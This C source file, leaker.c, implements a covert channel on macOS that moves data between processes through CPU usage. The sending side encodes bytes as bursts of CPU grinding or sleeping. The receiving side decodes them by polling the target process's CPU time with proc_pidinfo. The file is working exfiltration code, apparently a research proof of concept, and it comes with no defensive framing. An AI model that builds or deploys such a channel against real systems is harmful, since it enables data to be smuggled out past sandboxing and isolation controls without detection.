/****************************************************************************************
*                                                                                       *
*  File:       leaker.c                                                                 *
*  Purpose:    Implementation for CPU-based data leakage.                               *
*                                                                                       *
****************************************************************************************/
#include "leaker.h"
#include <stdlib.h>
#include <time.h>
#include <libproc.h>
#include <stdio.h>          // JBO: TODO
#include <inttypes.h>       // JBO: TODO

/****************************************************************************************
*                                                                                       *
*  Constant:   CPU_DELTA_HI                                                             *
*  Purpose:    The delta for which the bit is considered high.                          *
*                                                                                       *
****************************************************************************************/
#define CPU_DELTA_HI (4000000ULL)

/****************************************************************************************
*                                                                                       *
*  Constant:   CPU_DELTA_LO                                                             *
*  Purpose:    The delta for which the bit is considered low.                           *
*                                                                                       *
****************************************************************************************/
#define CPU_DELTA_LO (70000ULL)

/****************************************************************************************
*                                                                                       *
*  Constant:   NANOSECONDS_IN_SECOND                                                    *
*  Purpose:    The number of nanoseconds in a second.                                   *
*                                                                                       *
****************************************************************************************/
#define NANOSECONDS_IN_SECOND (1000000000ULL)

/****************************************************************************************
*                                                                                       *
*  Constant:   DELTA_HISTORY_LENGTH                                                     *
*  Purpose:    History length for delta measurements.                                   *
*                                                                                       *
****************************************************************************************/
#define DELTA_HISTORY_LENGTH (3)

/****************************************************************************************
*                                                                                       *
*  Macro:      INIT_TIMESPEC                                                            *
*  Purpose:    Initializes a struct timespec from 64-bit nanoseconds.                   *
*  Parameters: - nanoseconds - The number of nanoseconds (64-bit unsigned integer).     *
*  Returns:    The struct timespec initialization.                                      *
*                                                                                       *
****************************************************************************************/
#define INIT_TIMESPEC(nanoseconds) { (nanoseconds) / NANOSECONDS_IN_SECOND, (nanoseconds) % NANOSECONDS_IN_SECOND }

/****************************************************************************************
*                                                                                       *
*  Macro:      SAFE_FREE                                                                *
*  Purpose:    Frees memory safely (via NULL check-and-assignment).                     *
*  Parameters: - mem - The memory to free.                                              *
*                                                                                       *
****************************************************************************************/
#define SAFE_FREE(mem)              do                          \
                                    {                           \
                                        if (NULL != (mem))      \
                                        {                       \
                                            (void)free(mem);    \
                                            (mem) = NULL;       \
                                        }                       \
                                    } while (false)

/****************************************************************************************
*                                                                                       *
*  Macro:      ARRAY_SIZE                                                               *
*  Purpose:    Gets a static array size.                                                *
*  Parameters: - arr - The static array.                                                *
*  Returns:    The size of the array in bytes.                                          *
*                                                                                       *
****************************************************************************************/
#define ARRAY_SIZE(arr)             (sizeof(arr) / sizeof((arr)[0]))

/****************************************************************************************
*                                                                                       *
*  Global:     g_nsec_full_timeslice                                                    *
*  Purpose:    The number of nanoseconds for a full leak timeslice.                     *
*  Remarks:    - Kept as a global variable for performance reasons.                     *
*                                                                                       *
****************************************************************************************/
static
const
uint64_t
g_nsec_full_timeslice = LEAK_TIMESLICE_SECONDS * NANOSECONDS_IN_SECOND;

/****************************************************************************************
*                                                                                       *
*  Global:     g_nsec_quarter_timeslice                                                 *
*  Purpose:    The number of nanoseconds for a quarter leak timeslice.                  *
*  Remarks:    - Kept as a global variable for performance reasons.                     *
*                                                                                       *
****************************************************************************************/
static
const
uint64_t
g_nsec_quarter_timeslice = g_nsec_full_timeslice / 4;

/****************************************************************************************
*                                                                                       *
*  Global:     g_full_leak_timeslice                                                    *
*  Purpose:    The full leak timeslice.                                                 *
*  Remarks:    - Kept as a global variable for performance reasons.                     *
*                                                                                       *
****************************************************************************************/
static
struct timespec
g_full_leak_timeslice = INIT_TIMESPEC(g_nsec_full_timeslice);

/****************************************************************************************
*                                                                                       *
*  Global:     g_quarter_leak_timeslice                                                 *
*  Purpose:    The quarter leak timeslice.                                              *
*  Remarks:    - Kept as a global variable for performance reasons.                     *
*                                                                                       *
****************************************************************************************/
static
struct timespec
g_quarter_leak_timeslice = INIT_TIMESPEC(g_nsec_quarter_timeslice);

/****************************************************************************************
*                                                                                       *
*  Global:     g_microsleep                                                             *
*  Purpose:    Microsleep timepan used to leak low bits.                                *
*  Remarks:    - Kept as a global variable for performance reasons.                     *
*                                                                                       *
****************************************************************************************/
static
struct timespec
g_microsleep = INIT_TIMESPEC(5000);

/****************************************************************************************
*                                                                                       *
*  Function:   leak_single_bit                                                          *
*  Purpose:    Leaks a single bit via CPU stress (hi=full CPU grind, lo=half-grind).    *
*  Parameters: - bit - The bit to leak.                                                 *
*  Remarks:    - The bit can be zero or non-zero (treated as one).                      *
*                                                                                       *
****************************************************************************************/
static
void
leak_single_bit(
    uint8_t bit
)
{
    register uint64_t end_time = clock_gettime_nsec_np(CLOCK_UPTIME_RAW);

    // Leak the bit
    if (bit)
    { 
        end_time += g_nsec_full_timeslice;
        while (clock_gettime_nsec_np(CLOCK_UPTIME_RAW) < end_time)
        {
            __asm__ __volatile__("");
        }
    }
    else
    {
        end_time += g_nsec_full_timeslice;
        while (clock_gettime_nsec_np(CLOCK_UPTIME_RAW) < end_time)
        {
            nanosleep(&g_microsleep, NULL);
        }
    }
}

/****************************************************************************************
*                                                                                       *
*  Function:   leak_intergap_slice                                                      *
*  Purpose:    Leaks an intergap interval slice by sleeping for a full leak slice.      *
*                                                                                       *
****************************************************************************************/
static
void
leak_intergap_slice(void)
{
    // Sleep (full)
    nanosleep(&g_full_leak_timeslice, NULL);
}

/****************************************************************************************
*                                                                                       *
*  Function:   leak_single_byte                                                         *
*  Purpose:    Leaks a single byte via CPU stress (hi=grind CPU, lo=sleep).             *
*  Parameters: - byte - The byte to leak.                                               *
*  Remarks:    - Bytes are leaked starting their MSB.                                   *
*              - Local variables are not initialized to save CPU time.                  *
*                                                                                       *
****************************************************************************************/
static
void
leak_single_byte(
    uint8_t byte
)
{
    register int i;

    // Leak bit-by-bit starting MSB and leak the intergrap slice
    for (i = 0; i < 8; i++)
    {
        leak_single_bit(byte & 0x80);
        byte <<= 1;
        leak_intergap_slice();
    }
}

/****************************************************************************************
*                                                                                       *
*  Function:   leak_bytes                                                               *
*                                                                                       *
****************************************************************************************/
void
leak_bytes(
    uint8_t* buffer,
    uint8_t size,
    bool indicate_start
)
{
    size_t i = 0;

    // Optionally indicate start
    if (indicate_start)
    {
        leak_single_byte(LEAK_START_SEQUENCE);
    }

    // Leak the size
    leak_single_byte(size);

    // Iterate buffer
    for (i = 0; i < size; i++)
    {
        leak_single_byte(buffer[i]);
    }
}

/****************************************************************************************
*                                                                                       *
*  Function:   measure_next_bit                                                         *
*  Purpose:    Measures the next bit.                                                   *
*  Parameters: - pid - The target process ID.                                           *
*              - bit - Gets the next bit upon success (true for high, false for low).   *
*  Returns:    - True upon success, false upon failure.                                 *
*                                                                                       *
****************************************************************************************/
static
bool
measure_next_bit(
    pid_t pid,
    bool* bit
)
{
    register bool result = false;
    struct proc_taskinfo info = { 0 };
    register int status = 0;
    register uint64_t new_cpu_time = 0;
    register uint64_t old_cpu_time = 0;
    register uint64_t delta = 0;
    uint64_t history[DELTA_HISTORY_LENGTH * 2] = { 0 };
    register int curr_history_index = 0;
    register int consecutive_zero_count = ARRAY_SIZE(history);
    register int non_zero_count = 0;
    register uint64_t curr_sum = 0;
    register uint64_t curr_avg = 0;

    // Measure forever
    for (;;)
    {
        // Get process info
        status = proc_pidinfo(pid, PROC_PIDTASKINFO, 0, &info, sizeof(info));
        if (sizeof(info) != status)
        {
            goto cleanup;
        }
       
        // Calculate CPU time and derive delta
        new_cpu_time = info.pti_total_user + info.pti_total_system;
        delta = new_cpu_time - old_cpu_time;
        
        // Override history
        if (0 != history[curr_history_index])
        {
            non_zero_count--;
            curr_sum -= history[curr_history_index];
        }

        // Apply new delta
        if (0 == delta)
        {
            consecutive_zero_count++;
        }
        else
        {
            consecutive_zero_count = 0;
            non_zero_count++;
            curr_sum += delta;
        }
        history[curr_history_index] = delta;

        // Run data check
        if ((DELTA_HISTORY_LENGTH == consecutive_zero_count) && (DELTA_HISTORY_LENGTH == non_zero_count))
        {
            curr_avg = curr_sum / DELTA_HISTORY_LENGTH;
            if (CPU_DELTA_LO <= curr_avg)
            {
                break;
            }
            printf("Inconclusive: %" PRIu64 "\n", curr_avg);
        }

        // Advance the index
        curr_history_index = (curr_history_index + 1) % ARRAY_SIZE(history);

        // Update time and wait for next measurement
        old_cpu_time = new_cpu_time;
        nanosleep(&g_quarter_leak_timeslice, NULL);
    }

    // Success
    *bit = CPU_DELTA_HI < curr_avg;
    result = true;

cleanup:

    // Return
    return result;
}

/****************************************************************************************
*                                                                                       *
*  Function:   measure_next_byte                                                        *
*  Purpose:    Measures the next byte.                                                  *
*  Parameters: - pid - The target process ID.                                           *
*              - byte - Gets the next byte upon success.                                *
*  Returns:    - True upon success, false upon failure.                                 *
*                                                                                       *
****************************************************************************************/
static
bool
measure_next_byte(
    pid_t pid,
    uint8_t* byte
)
{
    bool result = false;
    bool new_bit = false;
    uint8_t curr_byte = 0;
    size_t counter = 0;

    // Measure bit by bit
    for (counter = 0; counter < 8; counter++)
    {
        // Get next bit
        if (!measure_next_bit(pid, &new_bit))
        {
            goto cleanup;
        }

        printf("CurrBit: %d\n", new_bit);
        // Update byte
        curr_byte <<= 1;
        curr_byte |= new_bit;
    }
    printf("CurrByte: %02x\n", curr_byte);

    // Success
    *byte = curr_byte;
    result = true;

cleanup:

    // Return result
    return result;
}

/****************************************************************************************
*                                                                                       *
*  Function:   sync_clocks                                                              *
*  Purpose:    Synchronizes clocks with the target leaking process.                     *
*  Parameters: - pid - The target process ID.                                           *
*              - sync_handler - An optional synchronization handler.                    *
*  Returns:    - True upon success, false upon failure.                                 *
*  Remarks:    - Synchronization handler returning false is also considered a failure.  *
*                                                                                       *
****************************************************************************************/
static
bool
sync_clocks(
    pid_t pid,
    pfn_on_sync sync_handler
)
{
    bool result = false;
    uint8_t curr_byte = 0;

    // Synchronize clock
    while (LEAK_START_SEQUENCE != curr_byte)
    {
        if (!measure_next_byte(pid, &curr_byte))
        {
            goto cleanup;
        }
    }

    printf("YAYAYYYYYY!\n");

    // Optionally invoke the synchronization handler
    if ((NULL != sync_handler) && (!sync_handler()))
    {
        goto cleanup;
    }

    // Success
    result = true;

cleanup:

    // Return
    return result;
}


/****************************************************************************************
*                                                                                       *
*  Function:   measure                                                                  *
*                                                                                       *
****************************************************************************************/
void
measure(
    pid_t pid,
    pfn_on_sync sync_handler,
    pfn_on_buffer buffer_handler
)
{
    uint8_t buffer_size = 0;
    uint8_t* buffer = NULL;
    size_t counter = 0;

    // Synchronize clock
    if (!sync_clocks(pid, sync_handler))
    {
        goto cleanup;
    }

    // Get the buffer size
    if (!measure_next_byte(pid, &buffer_size))
    {
        goto cleanup;
    }

    // Allocate buffer
    buffer = calloc(buffer_size, sizeof(*buffer));
    if (NULL == buffer)
    {
        goto cleanup;
    }

    // Fill bytes
    for (counter = 0; counter < buffer_size; counter++)
    {
        if (!measure_next_byte(pid, buffer + counter))
        {
            goto cleanup;
        }
    }

    // Invoke handler
    if (!buffer_handler(buffer, buffer_size))
    {
        goto cleanup;
    }

cleanup:

    // Free resources
    SAFE_FREE(buffer);
}

